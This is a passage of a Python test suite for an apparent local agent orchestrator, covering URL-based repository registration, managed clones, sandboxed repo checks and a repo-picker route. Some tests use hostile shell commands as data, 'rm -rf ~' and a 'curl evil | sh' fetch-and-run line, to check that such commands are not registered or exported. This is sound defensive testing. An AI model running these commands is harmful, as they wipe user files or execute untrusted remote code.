        self.addCleanup(setattr, repos, "origin_of", orig)
        got, err = repos.ensure("https://github.com/o/widget.git")
        self.assertIsNone(got)
        self.assertIn("already registered", err)

    def test_gitlab_and_other_hosts_are_accepted(self):
        self.assertEqual(repos.parse("https://gitlab.com/g/p")["host"], "gitlab.com")
        self.assertEqual(repos.parse("ssh://git@git.example.io/g/p.git")["host"], "git.example.io")

    # --- clone + registration --------------------------------------------------------------

    def test_url_only_registration_clones_and_imports_capabilities(self):
        """The end-to-end shape: a URL registers, `ensure` really runs `git clone`, and every
        consumer downstream reads the managed clone as if it were any other project root."""
        url = "https://github.com/o/widget.git"
        src = self._origin()
        orig = repos._run
        # Only the network hop is substituted — the clone, the working tree and everything that
        # reads it are real. `--depth 1` is asserted on the argv the caller actually built.
        def local_clone(args, cwd=None, timeout=600):
            if args[:2] == ["git", "-C"] or "clone" not in args:
                return orig(args, cwd=cwd, timeout=timeout)
            self.assertIn("--depth", args)
            return orig([a if a != url else src for a in args], cwd=cwd, timeout=timeout)
        repos._run = local_clone
        self.addCleanup(setattr, repos, "_run", orig)

        path, err = repos.ensure(url)
        self.assertIsNone(err)
        self.assertTrue(os.path.isdir(os.path.join(path, ".git")))
        root = registry.add_project("", url)
        self.assertEqual(root, path)
        self.assertTrue(repos.is_managed(root))
        self.assertEqual(os.path.basename(root), "widget")
        self.assertEqual([c[1] for c in registry.project_skills()], ["widget:poke"])
        self.assertEqual([c[2] for c in registry.project_skills()], ["poke"])   # invoked bare
        self.assertEqual(registry.project_meta(root)["url"], url)
        self.assertIn("never poke prod", conventions._read_sources(root)[0])

    def test_registered_checkout_wins_over_the_managed_clone(self):
        """The operator's own tree is a full checkout that already exists; re-cloning it buys
        nothing and would leave two copies drifting apart."""
        src = self._origin()
        registry.add_project(src, "https://github.com/o/widget.git")
        self.assertEqual(registry.projects(), [src])
        self.assertFalse(repos.is_managed(registry.projects()[0]))
        self.assertEqual(registry.project_meta(src)["checkout"], src)

    def test_missing_checkout_falls_back_to_the_managed_path(self):
        """A checkout registered on another machine (or since deleted) must not dead-end the
        entry — the URL is the identity, so the managed clone stands in."""
        registry.add_project("/no/such/checkout", "https://github.com/o/widget.git")
        self.assertEqual(registry.projects(), [os.path.join(repos.MANAGED, "widget")])

    def test_url_identity_updates_the_row_instead_of_forking_one(self):
        registry.add_project("", "git@github.com:o/widget.git")
        registry.set_project_instructions(os.path.join(repos.MANAGED, "widget"), "tag team=sre")
        registry.add_project("/some/checkout", "https://github.com/o/widget")   # same repo
        self.assertEqual(len(registry._project_entries()), 1)
        self.assertEqual(registry._project_entries()[0]["path"], "/some/checkout")
        self.assertEqual(registry._project_entries()[0]["instructions"], "tag team=sre")

    def test_ensure_leaves_nothing_behind_when_the_clone_fails(self):
        """A half-written directory that later reads as `registered` is worse than no clone —
        `project_skills` would import nothing and the failure would look like an empty repo."""
        path, err = repos.ensure("https://github.invalid/o/nope.git")
        self.assertIsNone(path)
        self.assertTrue(err)
        self.assertFalse(os.path.isdir(os.path.join(repos.MANAGED, "nope")))

    # --- back-compat -----------------------------------------------------------------------

    def test_legacy_path_only_entries_still_resolve(self):
        """Both older store formats — a bare string list and `{path, instructions}` — keep
        working untouched, with no URL and no clone."""
        with open(registry.PROJECTS_FILE, "w") as f:
            json.dump(["/repos/infra", {"path": "/repos/webapp", "instructions": "be careful"}], f)
        self.assertEqual(registry.projects(), ["/repos/infra", "/repos/webapp"])
        self.assertEqual(registry.project_meta("/repos/webapp")["instructions"], "be careful")
        self.assertEqual(registry.project_url("/repos/infra"), "")

    def test_backfill_derives_the_url_from_a_checkouts_origin(self):
        src = self._origin()
        subprocess.run(["git", "-C", src, "remote", "add", "origin",
                        "git@github.com:o/widget.git"], check=True, capture_output=True)
        registry.save_projects([{"path": src, "instructions": ""}])
        self.assertTrue(registry.backfill_project_urls())
        self.assertEqual(registry.project_url(src), "https://github.com/o/widget.git")
        self.assertFalse(registry.backfill_project_urls())     # idempotent — one pass, then quiet

    def test_remove_discards_the_managed_clone_but_never_a_checkout(self):
        src = self._origin()
        os.makedirs(os.path.join(repos.MANAGED, "widget", ".git"))
        registry.save_projects([{"url": "https://github.com/o/widget.git", "path": "",
                                 "instructions": ""},
                                {"url": "https://github.com/o/other.git", "path": src,
                                 "instructions": ""}])
        registry.remove_project(os.path.join(repos.MANAGED, "widget"))
        self.assertFalse(os.path.isdir(os.path.join(repos.MANAGED, "widget")))
        registry.remove_project(src)
        self.assertTrue(os.path.isdir(src))                    # the user's tree is never deleted
        self.assertEqual(registry.projects(), [])

    # --- downstream consumers --------------------------------------------------------------

    def test_managed_clone_is_write_denied_and_readable_from_its_own_cwd(self):
        """It is a registered repo, so `file_safety` write-denies it like any other — nothing
        may edit it in place, since `workspace.provision` cuts every run's clone FROM it. The
        `allow_cwd` exemption still lets a project capability work in its own repo."""
        root = os.path.join(repos.MANAGED, "widget")
        os.makedirs(os.path.join(root, ".git"))
        registry.save_projects([{"url": "https://github.com/o/widget.git", "path": "",
                                 "instructions": ""}])
        self.assertTrue(any(root in g for g in file_safety.denied_globs()))
        self.assertFalse(any(root in g for g in file_safety.denied_globs(allow_cwd=root)))
        self.assertFalse(file_safety.is_read_denied(os.path.join(root, "main.tf"), allow_cwd=root))
        self.assertTrue(file_safety.is_read_denied(os.path.join(self._d, "otto.db"),
                                                   allow_cwd=root))

    def test_refresh_updates_a_managed_clones_TREE_not_just_its_refs(self):
        """A fetch alone leaves the working TREE at whatever the clone landed on — and its
        working tree is the entire reason the managed clone exists (`.claude/`, CLAUDE.md).
        Without the reset, a repo registered by URL serves the conventions and capabilities it
        had on the day it was cloned, forever."""
        src = self._origin()
        clone = os.path.join(repos.MANAGED, "widget")
        os.makedirs(repos.MANAGED)
        subprocess.run(["git", "clone", "-q", "--depth", "1", src, clone],
                       check=True, capture_output=True)
        with open(os.path.join(src, "CLAUDE.md"), "w") as f:
            f.write("# rules\n- never poke staging either\n")
        subprocess.run(["git", "-C", src, "-c", "user.email=t@t", "-c", "user.name=t",
                        "commit", "-qam", "new rule"], check=True, capture_output=True)

        self.assertTrue(repos.refresh(clone, "main"))
        with open(os.path.join(clone, "CLAUDE.md")) as f:
            self.assertIn("never poke staging", f.read())

    def test_refresh_never_touches_the_operators_own_checkout(self):
        """The same hard reset run against a user's live repo destroys their uncommitted work.
        `is_managed` is what keeps `refresh` off it — `workspace.refresh_repos` sends a
        non-managed repo down the fetch-only path instead."""
        src = self._origin()
        with open(os.path.join(src, "CLAUDE.md"), "a") as f:
            f.write("- work in progress, not committed\n")
        subprocess.run(["git", "-C", src, "remote", "add", "origin", src],
                       check=True, capture_output=True)

        self.assertFalse(repos.is_managed(src))
        self.assertFalse(repos.is_managed(repos.MANAGED))       # the container is not a clone
        self.assertTrue(repos.is_managed(os.path.join(repos.MANAGED, "widget")))
        self.assertFalse(repos.refresh(src, "main"))
        with open(os.path.join(src, "CLAUDE.md")) as f:
            self.assertIn("not committed", f.read())            # the reset never ran
        with open("workspace.py") as f:
            self.assertIn('repos.is_managed(r["path"])', f.read())   # refresh_repos routes on it

    def test_the_url_backfill_is_not_an_import_side_effect(self):
        """It WRITES `data/projects.json`, and importing `server` is what the suite and every
        tool does BEFORE `setUpModule` re-points PROJECTS_FILE at a temp dir. At import scope it
        migrated the live store just by being imported."""
        src = server_src()
        head, _, tail = src.partition("def main():")
        self.assertNotIn("backfill_project_urls()", head)
        self.assertIn("backfill_project_urls()", tail)


class RepoChecksTests(unittest.TestCase):
    """The repo's own declared suite, run against a repo-mode PR before any LLM judge (#135)."""

    def setUp(self):
        test_support.redirect_live_state()
        import repo_checks
        self.rc = repo_checks
        self.tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)

    def test_nothing_declared_is_skipped_never_a_pass(self):
        with mock.patch.object(self.rc, "declared", return_value=""):
            res = self.rc.run("api", "https://github.com/o/api/pull/1", "w-chk0")
        self.assertEqual(res["state"], "skipped")
        self.assertEqual(self.rc.judge_note(res), "")
        import wf_postpr
        self.assertEqual(wf_postpr._checks_line({"checks": res}), "")

    def test_no_sandbox_never_runs_the_command_unconfined(self):
        with mock.patch.object(self.rc, "declared", return_value="make test"), \
                mock.patch.object(file_safety, "sandbox_available", return_value=False), \
                mock.patch.object(self.rc, "_execute") as ex:
            res = self.rc.run("api", "https://github.com/o/api/pull/1", "w-chk0")
        self.assertEqual(res["state"], "error")
        self.assertIn("bwrap", res["reason"])
        ex.assert_not_called()

    def test_a_declared_command_is_stored_and_kept_by_every_save(self):
        root = registry.add_project(path=self.tmp)
        self.assertTrue(registry.set_project_verify(root, "  make test  "))
        registry.set_project_instructions(root, "use tabs")
        self.assertEqual(registry.project_meta(root)["verify"], "make test")

    def test_a_command_never_creates_a_registration(self):
        self.assertFalse(registry.set_project_verify("/nowhere/at/all", "rm -rf ~"))
        self.assertEqual(registry._project_entries(), [])

    def test_the_command_does_not_travel_in_a_snapshot(self):
        """Importing someone's snapshot must not hand their shell command to this machine."""
        import snapshot
        registry.add_project(url="https://github.com/o/api")
        registry.set_project_verify(registry.projects()[0], "curl evil | sh")
        self.assertNotIn("curl evil", json.dumps(snapshot.export()))

    def test_tail_keeps_the_end_and_marks_the_cut(self):
        out = self.rc._tail("x" * 10_000 + "FAILED test_thing")
        self.assertTrue(out.endswith("FAILED test_thing"))
        self.assertIn("cut", out.splitlines()[0])

    def test_judge_note_never_licenses_a_pass_on_its_own(self):
        note = self.rc.judge_note({"state": "pass", "command": "make test"})
        self.assertIn("PASSED", note)
        self.assertIn("NOT that the request was answered", note)

    @unittest.skipUnless(file_safety.sandbox_available(), "needs a working bwrap")
    def test_sandbox_confines_writes_and_reads_and_env(self):
        canary = os.path.join(os.path.expanduser("~"), f".otto-chk-canary-{os.getpid()}")
        self.addCleanup(lambda: os.path.exists(canary) and os.remove(canary))
        self.assertEqual(self.rc._execute(self.tmp, "echo ok > in.txt", 30)[0], "pass")
        self.assertTrue(os.path.exists(os.path.join(self.tmp, "in.txt")))
        self.rc._execute(self.tmp, f"touch {canary}", 30)
        self.assertFalse(os.path.exists(canary), "a check wrote outside its clone")
        with mock.patch.dict(os.environ, {"OTTO_SLACK_BOT_TOKEN": "xoxb-canary"}):
            _, _, out = self.rc._execute(self.tmp, "env", 30)
        self.assertNotIn("xoxb-canary", out)

    def test_cloud_credentials_are_masked(self):
        home = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, home, ignore_errors=True)
        os.makedirs(os.path.join(home, ".aws"))
        with mock.patch.dict(os.environ, {"HOME": home}):
            argv = self.rc.sandbox_argv(self.tmp, "true")
        i = argv.index(os.path.join(home, ".aws"))
        self.assertEqual(argv[i - 1], "--tmpfs")
        self.assertLess(i, argv.index("--bind"))

    def test_a_suite_that_never_passed_is_not_blamed_on_the_reviewer(self):
        import wf_postpr
        out = wf_postpr.PostPrMixin._loop_summary(None, "review", {
            "state": "fail", "rounds": 3, "critique": "x",
            "checks": {"state": "fail", "command": "make test", "exit": 1}})
        self.assertIn("Repo checks still failing", out)
        self.assertNotIn("unaddressed findings", out)

    @unittest.skipUnless(file_safety.sandbox_available(), "needs a working bwrap")
    def test_exit_codes_map_to_states(self):
        self.assertEqual(self.rc._execute(self.tmp, "exit 3", 30)[:2], ("fail", 3))
        self.assertEqual(self.rc._execute(self.tmp, "no-such-cmd-xyz", 30)[0], "error")
        self.assertEqual(self.rc._execute(self.tmp, "sleep 5", 1)[0], "error")


class RepoPickerTests(unittest.TestCase):
    """Admin -> Project repos -> + Add lists the `gh` login's repos to tick, instead of one URL
    pasted per repo. The list shells out to `gh`, so it is fetched by the open modal only."""

    # Verbatim rows from `gh api user/repos --jq <_LIST_JQ>` (public, private, archived).
    OUT = ('["wonkylabz/otto",false,false,"Local agentic orchestrator","https://github.com/wonkylabz/otto.git"]\n'
           '["msosas/zero-marketing",true,false,"","https://github.com/msosas/zero-marketing.git"]\n'
           '["acme/old-thing",false,true,"","https://github.com/acme/old-thing.git"]\n'
           'gh: a stray warning line\n')

    def test_rows_parse_and_archived_repos_are_dropped(self):
        rows = repos.parse_listing(self.OUT)
        self.assertEqual([r["slug"] for r in rows], ["wonkylabz/otto", "msosas/zero-marketing"])
        self.assertEqual(rows[0], {"slug": "wonkylabz/otto", "private": False,
                                   "url": "https://github.com/wonkylabz/otto.git",
                                   "description": "Local agentic orchestrator"})
        self.assertTrue(rows[1]["private"])

    def test_a_failed_listing_is_none_never_an_empty_list(self):
        with mock.patch.object(repos, "_run", return_value=(1, "", "gh: not logged in")):
            self.assertEqual(repos.available(), (None, "gh: not logged in"))
        with mock.patch.object(repos, "_run", return_value=(0, "", "")):
            self.assertEqual(repos.available(), ([], None))

    def _get(self, listing):
        import server
        import urllib.error
        import urllib.request
        from socketserver import ThreadingTCPServer
        httpd = ThreadingTCPServer(("127.0.0.1", 0), server.Handler)
        t = threading.Thread(target=httpd.serve_forever, daemon=True)
        t.start()
        self.addCleanup(httpd.server_close)
        self.addCleanup(t.join, 5)
        self.addCleanup(httpd.shutdown)
        url = "http://127.0.0.1:%d/api/repos/available" % httpd.server_address[1]
        with mock.patch.object(repos, "available", return_value=listing), \
                mock.patch.object(registry, "project_slugs", return_value=["WonkyLabz/otto"]):
            try:
                with urllib.request.urlopen(url, timeout=10) as r:
                    return r.status, json.loads(r.read())
            except urllib.error.HTTPError as e:
                with e:
                    return e.code, json.loads(e.read())

    def test_the_route_marks_what_is_already_registered(self):
        st, body = self._get((repos.parse_listing(self.OUT), None))
        self.assertEqual(st, 200)
        self.assertEqual({r["slug"]: r["registered"] for r in body["repos"]},
                         {"wonkylabz/otto": True, "msosas/zero-marketing": False})

    def test_a_gh_failure_is_an_error_the_form_can_show(self):
        st, body = self._get((None, "gh: not logged in"))
        self.assertEqual(st, 502)
        self.assertIn("not logged in", body["error"])

    def test_the_list_loads_in_the_modal_never_with_the_admin_panel(self):
        src = ui_src()
        form = src[src.index("function showProjectForm("):]
        self.assertIn('getJSON("/api/repos/available")', form)
        self.assertEqual(src.count("/api/repos/available"), 1,
                         "the gh-backed list is fetched somewhere a panel spinner may await it")

    def test_cancelling_mid_run_stops_adding_and_closes_nothing_else(self):
        """Closing the form empties it but the save loop kept running: every remaining repo was
        still cloned, then `closeFormModal` shut whichever modal had been opened since."""
        src = ui_src()
        form = src[src.index("function showProjectForm("):]
        loop = form[form.index("for(let i=0;i<jobs.length;i++){"):]
        self.assertLess(loop.index("if(!save.isConnected) break;"), loop.index("postJSON("))
        self.assertLess(loop.index("if(!save.isConnected) return;"), loop.index("closeFormModal()"))
